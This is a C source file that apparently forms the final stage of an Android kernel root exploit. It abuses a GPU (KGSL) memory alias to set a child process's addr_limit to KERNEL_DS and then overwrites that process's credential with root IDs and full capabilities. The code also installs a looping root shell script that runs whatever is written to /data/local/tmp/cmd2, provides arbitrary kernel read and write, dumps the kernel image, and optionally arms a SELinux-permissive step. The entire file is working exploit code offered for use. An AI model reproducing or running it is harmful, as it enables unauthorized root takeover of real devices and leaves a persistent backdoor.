/*
 * A002SO root endgame: the child owns the credential write.
 *
 * The parent raises the selected child's addr_limit to KERNEL_DS through the
 * KGSL alias.  With UAO, that child's read() then lands in kernel memory, so
 * it zeroes the uid/gid block of its own cred and fills the capability sets.
 *
 * The default endgame lets that same child exec the watcher.  Exec copies the
 * rooted credential with prepare_exec_creds() and commits it normally, so the
 * kernel never sees a forged cred reference and no refcount is unbalanced.
 * The older two-child handoff (share the cred pointer with another child) is
 * still available behind SEC_SELF_EXEC=0, but it leaves the first child
 * pointing at a credential whose two references the exec consumed.
 *
 * The parent fsyncs a step log to /data/local/tmp/route_progress.  The child
 * must never log: with addr_limit=KERNEL_DS every file write is an ITER_KVEC
 * memcpy, which faults on PAN (and would oops on a read-only KDP page).
 */
#define _GNU_SOURCE
#include "addr_limit_route.h"

#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdarg.h>
#include <stdio.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

#include "target_profile.h"

/* cred layout: uid..fsgid at 0x04, cap_inheritable..cap_bset at 0x28. */
#define CRED_UID_BLOCK_LEN 0x20
#define CRED_CAP_BLOCK_OFF 0x28
#define CRED_CAP_BLOCK_LEN 0x28

#define WATCHER KRW_DIR "/rs"
#define ROOT_ID KRW_DIR "/root_id"

struct addr_limit_state {
    volatile uint64_t cred;
    volatile int shell_go;
    volatile int root_done;
    volatile int root_stage;
    /* kernel read/write service */
    volatile uint64_t krw_addr;
    volatile uint64_t krw_len;
    volatile int krw_op;
    volatile int krw_done;
    volatile int krw_status;
};

/* cred value that puts the child into the kernel read/write service */
#define ADDR_LIMIT_KRW_SENTINEL (UINT64_MAX - 1)

static struct addr_limit_state *g_state;
static int g_state_count;
static const struct target_profile *g_profile;
static int g_zero_fd = -1;
static int g_caps_fd = -1;
static int g_route_fd = -1;
static int g_kread_w = -1, g_kread_r = -1;
static int g_kwrite_w = -1, g_kwrite_r = -1;
static int g_kdump_w = -1;

/*
 * The KERNEL_DS child cannot use its own userspace buffers for I/O: this
 * kernel's iov_iter_init() turns every buffer into ITER_KVEC when the
 * address limit is KERNEL_DS, so the copy is a plain memcpy.  A user buffer
 * would fault, and a read-only kernel page would oops.  The service child
 * therefore only ever passes kernel addresses, and talks to the parent
 * through inherited file descriptors and shared memory.
 */
static void krw_service(int idx) {
    int rdw = g_kread_w, kwr = g_kwrite_r, kdump = g_kdump_w;
    for (;;) {
        /*
         * Busy-wait in userspace.  A syscall here (even usleep/nanosleep)
         * copies from a userspace buffer, which this kernel rejects with
         * "kernel access to user memory with fs=KERNEL_DS" and kills the
         * task.  Shared-memory polling needs no syscall.
         */
        while (!g_state[idx].krw_op)
            __asm__ volatile("yield" ::: "memory");
        int op = g_state[idx].krw_op;
        uint64_t addr = g_state[idx].krw_addr;
        uint64_t len = g_state[idx].krw_len;
        ssize_t r = -1;
        if (op == 1 && rdw >= 0) {              /* kernel -> file */
            (void)lseek(rdw, 0, SEEK_SET);
            r = write(rdw, (void *)(uintptr_t)addr, (size_t)len);
        } else if (op == 2 && kwr >= 0) {       /* file -> kernel */
            (void)lseek(kwr, 0, SEEK_SET);
            r = read(kwr, (void *)(uintptr_t)addr, (size_t)len);
        } else if (op == 3 && kdump >= 0) {     /* kernel -> sequential dump */
            r = write(kdump, (void *)(uintptr_t)addr, (size_t)len);
            if (r == (ssize_t)len)
                (void)fsync(kdump);             /* survive a later panic */
        }
        g_state[idx].krw_status = (int)r;
        g_state[idx].krw_op = 0;
        __sync_synchronize();
        g_state[idx].krw_done = 1;
        __sync_synchronize();
    }
}

int addr_limit_krw(int idx, int op, uint64_t addr, uint64_t len) {
    if (!g_state || idx < 0 || idx >= g_state_count) {
        errno = EINVAL;
        return -1;
    }
    g_state[idx].krw_addr = addr;
    g_state[idx].krw_len = len;
    g_state[idx].krw_status = -999;
    g_state[idx].krw_done = 0;
    __sync_synchronize();
    g_state[idx].krw_op = op;
    __sync_synchronize();
    for (int i = 0; i < 60000; i++) {
        __sync_synchronize();
        if (g_state[idx].krw_done) return g_state[idx].krw_status;
        usleep(500);
    }
    errno = ETIMEDOUT;
    return -2;
}

int addr_limit_krw_fds(int *kread_r, int *kwrite_w) {
    if (kread_r) *kread_r = g_kread_r;
    if (kwrite_w) *kwrite_w = g_kwrite_w;
    return 0;
}

int addr_limit_krw_arm(int idx) {
    if (!g_state || idx < 0 || idx >= g_state_count) {
        errno = EINVAL;
        return -1;
    }
    g_state[idx].cred = ADDR_LIMIT_KRW_SENTINEL;
    __sync_synchronize();
    return 0;
}

static void route_progress(const char *fmt, ...) {
    char buf[256];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (g_route_fd < 0)
        g_route_fd = open(KRW_DIR "/route_progress",
                          O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (g_route_fd >= 0) {
        (void)!write(g_route_fd, buf, strlen(buf));
        fsync(g_route_fd);
    }
    printf("[r] %s", buf);
    fflush(stdout);
}


int addr_limit_prepare(const struct target_profile *profile, int children) {
    if (!profile || children <= 0) {
        errno = EINVAL;
        return -1;
    }
    g_state = mmap(NULL, sizeof(*g_state) * (size_t)children,
                   PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (g_state == MAP_FAILED) {
        g_state = NULL;
        return -1;
    }
    memset(g_state, 0, sizeof(*g_state) * (size_t)children);
    g_state_count = children;
    g_profile = profile;

    static const char script[] =
        "#!/system/bin/sh\n"
        "id > /data/local/tmp/root_id 2>&1\n"
        "getenforce >> /data/local/tmp/root_id 2>&1\n"
        "while true; do\n"
        "  if [ -s /data/local/tmp/cmd2 ]; then\n"
        "    /system/bin/cp /data/local/tmp/cmd2 /data/local/tmp/run2\n"
        "    : > /data/local/tmp/cmd2\n"
        "    /system/bin/sh /data/local/tmp/run2 >> /data/local/tmp/out2 2>&1\n"
        "  fi\n"
        "  /system/bin/sleep 1\n"
        "done\n";
    int fd = open(KRW_DIR "/zeros", O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (fd >= 0) {
        char zeros[64] = {0};
        (void)!write(fd, zeros, sizeof(zeros));
        close(fd);
    }
    fd = open(KRW_DIR "/caps", O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (fd >= 0) {
        /*
         * Only valid capability bits may be set: the kernel renders the raw
         * 64-bit sets, and the root check compares against the cap_last_cap
         * mask.  Bits above cap_last_cap must stay zero.
         */
        uint64_t capset = profile->cap_last_cap >= 63
                          ? UINT64_MAX
                          : ((1ULL << (profile->cap_last_cap + 1)) - 1);
        uint64_t caps[CRED_CAP_BLOCK_LEN / sizeof(uint64_t)];
        for (size_t i = 0; i < sizeof(caps) / sizeof(caps[0]); i++)
            caps[i] = capset;
        (void)!write(fd, caps, sizeof(caps));
        close(fd);
    }
    fd = open(WATCHER, O_WRONLY | O_CREAT | O_TRUNC, 0777);
    if (fd >= 0) {
        (void)!write(fd, script, sizeof(script) - 1);
        close(fd);
        (void)chmod(WATCHER, 0777);
    }
    g_zero_fd = open(KRW_DIR "/zeros", O_RDONLY);
    g_caps_fd = open(KRW_DIR "/caps", O_RDONLY);
    if (g_zero_fd < 0 || g_caps_fd < 0) {
        perror("open addr_limit helpers");
        return -1;
    }
    g_kread_w = open(KRW_DIR "/kread",
                     O_WRONLY | O_CREAT | O_TRUNC, 0666);
    g_kread_r = open(KRW_DIR "/kread", O_RDONLY);
    g_kwrite_w = open(KRW_DIR "/kwrite",
                      O_WRONLY | O_CREAT | O_TRUNC, 0666);
    g_kwrite_r = open(KRW_DIR "/kwrite", O_RDONLY);
    g_kdump_w = open(KRW_DIR "/kimage.bin",
                     O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (g_kread_w < 0 || g_kread_r < 0 || g_kwrite_w < 0 ||
        g_kwrite_r < 0 || g_kdump_w < 0) {
        perror("open krw files");
        return -1;
    }
    return 0;
}

void addr_limit_child(int idx) {
    if (!g_state || !g_profile || idx < 0 || idx >= g_state_count)
        _exit(1);
    /* The rooted child must outlive the exploit process. */
    (void)prctl(PR_SET_PDEATHSIG, 0, 0, 0, 0);
    uint64_t cred = g_state[idx].cred;
    if (cred == ADDR_LIMIT_KRW_SENTINEL)
        krw_service(idx);   /* never returns; no file writes from here */
    /*
     * Everything below runs with addr_limit == KERNEL_DS.  This kernel's
     * iov_iter_init() turns every I/O buffer into ITER_KVEC, so a file
     * write with a userspace buffer becomes a plain memcpy and faults on
     * PAN.  Do not log, print, or otherwise touch a file from here: only
     * the final exec (which resets addr_limit) may leave this task.
     */
    if (cred == UINT64_MAX) {
        /* The parent rooted the credential through the GPU window. */
    } else if (!cred) {
        _exit(1);
    } else {
        /*
         * Legacy path: the file read lands in kernel memory via ITER_KVEC.
         * KDP marks credential slabs read-only, so this write is expected
         * to fault; it is kept only for non-KDP targets.
         */
        if (g_zero_fd >= 0) {
            lseek(g_zero_fd, 0, SEEK_SET);
            (void)!read(g_zero_fd,
                        (void *)(uintptr_t)(cred + g_profile->cred_ids),
                        CRED_UID_BLOCK_LEN);
        }
        if (g_caps_fd >= 0) {
            lseek(g_caps_fd, 0, SEEK_SET);
            (void)!read(g_caps_fd,
                        (void *)(uintptr_t)(cred + CRED_CAP_BLOCK_OFF),
                        CRED_CAP_BLOCK_LEN);
        }
    }
    g_state[idx].root_stage = (getuid() == 0 && geteuid() == 0) ? 1 : 0;
    g_state[idx].root_done = 1;
    __sync_synchronize();
    if (g_state[idx].shell_go) {
        char *argv[] = { (char *)WATCHER, NULL };
        char *envp[] = { NULL };
        execve(WATCHER, argv, envp);
        _exit(127);
    }
    for (;;) {
        if (g_state[idx].shell_go) {
            char *argv[] = { (char *)WATCHER, NULL };
            char *envp[] = { NULL };
            execve(WATCHER, argv, envp);
            _exit(127);
        }
        usleep(10000);
    }
}

static int wait_root_done(int idx) {
    for (int i = 0; i < 200; i++) {
        __sync_synchronize();
        if (g_state[idx].root_done) return 0;
        usleep(10000);
    }
    return -1;
}

int addr_limit_wake_prewritten(int idx) {
    if (!g_state || idx < 0 || idx >= g_state_count) {
        errno = EINVAL;
        return -1;
    }
    g_state[idx].cred = UINT64_MAX;
    g_state[idx].shell_go = 1;
    __sync_synchronize();
    return 0;
}

int addr_limit_run(struct addr_limit_host *host,
                   const struct addr_limit_task *candidates,
                   size_t candidate_count,
                   struct addr_limit_task *root_out) {
    if (!host || !host->profile || !candidates || !candidate_count ||
        !host->gpu_read || !host->gpu_write || !host->write_addr_limit ||
        !host->find_tasks || !host->task_is_root || !host->env_flag ||
        !host->release || !root_out) {
        errno = EINVAL;
        return -1;
    }
    const struct target_profile *profile = host->profile;
    const struct addr_limit_task *anchor = &candidates[0];
    int self_exec = host->env_flag("SEC_SELF_EXEC", 1);
    int comm_test = host->env_flag("SEC_COMM_TEST", 0);

    route_progress("enter n=%zu anchor pid=%d idx=%d base=%016llx "
                   "cred=%016llx self_exec=%d comm_test=%d\n",
                   candidate_count, anchor->pid, anchor->idx,
                   (unsigned long long)anchor->page,
                   (unsigned long long)anchor->cred, self_exec, comm_test);

    /*
     * Re-verify the selected task before writing anything.  The scan ran a
     * few seconds ago; the window must still hold this child's task_struct
     * with the same pid, cred and USER_DS addr_limit.
     */
    uint32_t al[2] = {0}, ids[2] = {0}, cr[4] = {0};
    int al_rc = host->gpu_read(host->opaque,
                               anchor->page + profile->task_addr_limit,
                               al, 2);
    int ids_rc = host->gpu_read(host->opaque,
                                anchor->page + profile->task_pid, ids, 2);
    int cr_rc = host->gpu_read(host->opaque,
                               anchor->page + profile->task_real_cred,
                               cr, 4);
    uint64_t alv = ((uint64_t)al[1] << 32) | al[0];
    uint64_t realv = ((uint64_t)cr[1] << 32) | cr[0];
    uint64_t credv = ((uint64_t)cr[3] << 32) | cr[2];
    route_progress("verify rc=%d/%d/%d al=%016llx pid=%u tgid=%u "
                   "real=%016llx cred=%016llx\n",
                   al_rc, ids_rc, cr_rc, (unsigned long long)alv,
                   ids[0], ids[1], (unsigned long long)realv,
                   (unsigned long long)credv);
    if (al_rc < 0 || ids_rc < 0 || cr_rc < 0 ||
        ids[0] != (uint32_t)anchor->pid ||
        ids[1] != (uint32_t)anchor->pid ||
        realv != anchor->cred || credv != anchor->cred ||
        alv != profile->user_ds) {
        route_progress("anchor verify failed; aborting before any write\n");
        errno = ESTALE;
        return -1;
    }

    /*
     * Optional benign write test: rename the anchor's comm through the GPU
     * and read it back both through the GPU and through /proc.  This proves
     * the CP write path and GPU->CPU visibility on an 8-byte field before
     * anything touches kernel control state.
     */
    if (comm_test) {
        uint32_t before[2] = {0};
        (void)host->gpu_read(host->opaque,
                             anchor->page + profile->task_comm, before, 2);
        route_progress("comm before=%08x %08x\n", before[0], before[1]);
        uint32_t marker[2];
        memcpy(marker, "PWNTEST!", sizeof(marker));
        route_progress("comm write begin\n");
        int wrc = host->gpu_write(host->opaque,
                                  anchor->page + profile->task_comm,
                                  marker, 2);
        route_progress("comm write rc=%d\n", wrc);
        uint32_t back[2] = {0};
        int rrc = host->gpu_read(host->opaque,
                                 anchor->page + profile->task_comm, back, 2);
        route_progress("comm readback rc=%d value=%08x %08x\n", rrc,
                       back[0], back[1]);
        char path[64], comm[17] = {0};
        snprintf(path, sizeof(path), "/proc/%d/comm", (int)anchor->pid);
        int cf = open(path, O_RDONLY);
        if (cf >= 0) {
            (void)!read(cf, comm, sizeof(comm) - 1);
            close(cf);
        }
        route_progress("cpu comm='%s'\n", comm);
        if (wrc < 0 || rrc < 0 || memcmp(back, marker, sizeof(marker)) != 0) {
            route_progress("comm write test failed; aborting\n");
            errno = EIO;
            return -1;
        }
    }

    /* cpu_context.sp needs the task's own kernel VA; the mapped page is a
     * KGSL alias, so take it from group_leader (single-threaded child). */
    uint64_t task_kva = 0;
    uint32_t gl[2] = {0};
    route_progress("group_leader read begin\n");
    int gl_rc = host->gpu_read(host->opaque,
                               anchor->page + profile->task_group_leader,
                               gl, 2);
    if (gl_rc == 0) {
        uint64_t value = ((uint64_t)gl[1] << 32) | gl[0];
        if ((value & 0xffff000000000000ULL) == 0xffff000000000000ULL &&
            !(value & 7ULL))
            task_kva = value;
    }
    route_progress("group_leader read rc=%d kva=%016llx\n", gl_rc,
                   (unsigned long long)task_kva);
    if (host->env_flag("SEC_PERMISSIVE", 1)) {
        if (!task_kva || !host->perm_arm)
            fprintf(stderr, "[-] no group_leader kva; permissive skipped\n");
        else
            (void)host->perm_arm(host->opaque, anchor, task_kva,
                                 host->env_flag("SEC_PERM_TRIGGER", 1));
    }

    uint32_t kds[2] = { 0xffffffffu, 0xffffffffu };
    route_progress("addr_limit write begin\n");
    int wrc = host->gpu_write(host->opaque,
                              anchor->page + profile->task_addr_limit,
                              kds, 2);
    route_progress("addr_limit write rc=%d\n", wrc);
    if (wrc < 0) {
        perror("set child addr_limit=KERNEL_DS");
        return -1;
    }
    uint32_t obs[2] = {0};
    int orc = host->gpu_read(host->opaque,
                             anchor->page + profile->task_addr_limit,
                             obs, 2);
    uint64_t obsv = ((uint64_t)obs[1] << 32) | obs[0];
    route_progress("addr_limit readback rc=%d value=%016llx\n", orc,
                   (unsigned long long)obsv);
    if (orc < 0 || obsv != UINT64_MAX) {
        route_progress("addr_limit verify failed\n");
        errno = EIO;
        return -1;
    }

    printf("[*] child pid=%d addr_limit=KERNEL_DS, waking it\n", anchor->pid);
    g_state[anchor->idx].cred = anchor->cred;
    __sync_synchronize();
    route_progress("anchor wake begin idx=%d\n", anchor->idx);
    host->release(host->opaque, anchor->idx);
    route_progress("anchor woken; waiting root\n");
    if (wait_root_done(anchor->idx) < 0) {
        route_progress("anchor root wait timeout stage=%d\n",
                       g_state[anchor->idx].root_stage);
        fprintf(stderr, "[-] child %d did not finish the cred write\n",
                anchor->pid);
        return -1;
    }
    route_progress("anchor root_done stage=%d; proc check\n",
                   g_state[anchor->idx].root_stage);
    if (host->task_is_root(anchor->pid) < 0) {
        route_progress("task_is_root failed\n");
        fprintf(stderr, "[-] child %d did not become root\n", anchor->pid);
        return -1;
    }
    route_progress("anchor is root\n");
    printf("[+] child %d is uid/euid 0 with full caps\n", anchor->pid);

    if (self_exec) {
        /*
         * Same child executes the watcher.  exec resets addr_limit through
         * set_fs(USER_DS) and commits a copied, rooted credential through
         * the normal refcount path, so there is no dangling reference.
         */
        route_progress("self-exec set shell_go\n");
        g_state[anchor->idx].shell_go = 1;
        __sync_synchronize();
        int seen = 0;
        for (int i = 0; i < 1000; i++) {
            if (access(ROOT_ID, F_OK) == 0) { seen = 1; break; }
            usleep(10000);
        }
        route_progress("root_id seen=%d\n", seen);
        printf("[*] root_id:\n");
        (void)!system("/system/bin/cat /data/local/tmp/root_id 2>&1");
        if (!seen) {
            errno = ETIMEDOUT;
            return -1;
        }
        (void)!system("echo 'id; getenforce' > /data/local/tmp/cmd2 2>/dev/null");
        sleep(2);
        printf("[*] root shell output:\n");
        (void)!system("/system/bin/cat /data/local/tmp/out2 2>&1");
        *root_out = *anchor;
        route_progress("self-exec complete\n");
        return 0;
    }

    const struct addr_limit_task *shell = NULL;
    for (size_t i = 0; i < candidate_count; i++)
        if (candidates[i].pid != anchor->pid) { shell = &candidates[i]; break; }
    struct addr_limit_task rescan[16];
    size_t rescan_count = 0;
    if (!shell &&
        host->find_tasks(host->opaque, rescan, 16, &rescan_count) == 0) {
        for (size_t i = 0; i < rescan_count; i++)
            if (rescan[i].pid != anchor->pid) { shell = &rescan[i]; break; }
    }
    if (!shell) {
        fprintf(stderr, "[-] no second child for the root shell\n");
        return -1;
    }

    uint32_t cred_words[2] = {
        (uint32_t)anchor->cred, (uint32_t)(anchor->cred >> 32)
    };
    route_progress("shell cred write begin pid=%d\n", shell->pid);
    if (host->gpu_write(host->opaque,
                        shell->page + profile->task_real_cred,
                        cred_words, 2) < 0 ||
        host->gpu_write(host->opaque, shell->page + profile->task_cred,
                        cred_words, 2) < 0) {
        route_progress("shell cred write failed\n");
        perror("share the rooted cred with the shell child");
        return -1;
    }
    route_progress("shell cred write done\n");
    printf("[*] shell child pid=%d shares cred %016llx, exec rs\n",
           shell->pid, (unsigned long long)anchor->cred);
    g_state[shell->idx].cred = anchor->cred;
    g_state[shell->idx].shell_go = 1;
    __sync_synchronize();
    route_progress("shell wake begin idx=%d\n", shell->idx);
    host->release(host->opaque, shell->idx);

    for (int i = 0; i < 500; i++) {
        if (access(ROOT_ID, F_OK) == 0) break;
        usleep(10000);
    }
    printf("[*] root_id:\n");
    (void)!system("/system/bin/cat /data/local/tmp/root_id 2>&1");
    (void)!system("echo 'id; getenforce' > /data/local/tmp/cmd2 2>/dev/null");
    sleep(2);
    printf("[*] root shell output:\n");
    (void)!system("/system/bin/cat /data/local/tmp/out2 2>&1");
    *root_out = *anchor;
    return 0;
}

/* Accessor for the probe: patchinit drives the engine through
 * /proc/<probe pid>/mem at the g_state array, so it needs both the array
 * base and the element size.  Exposed rather than recomputed because the
 * mapping is anonymous. */
void *addr_limit_state_base(void) { return (void *)g_state; }
size_t addr_limit_state_elem(void) { return sizeof(struct addr_limit_state); }
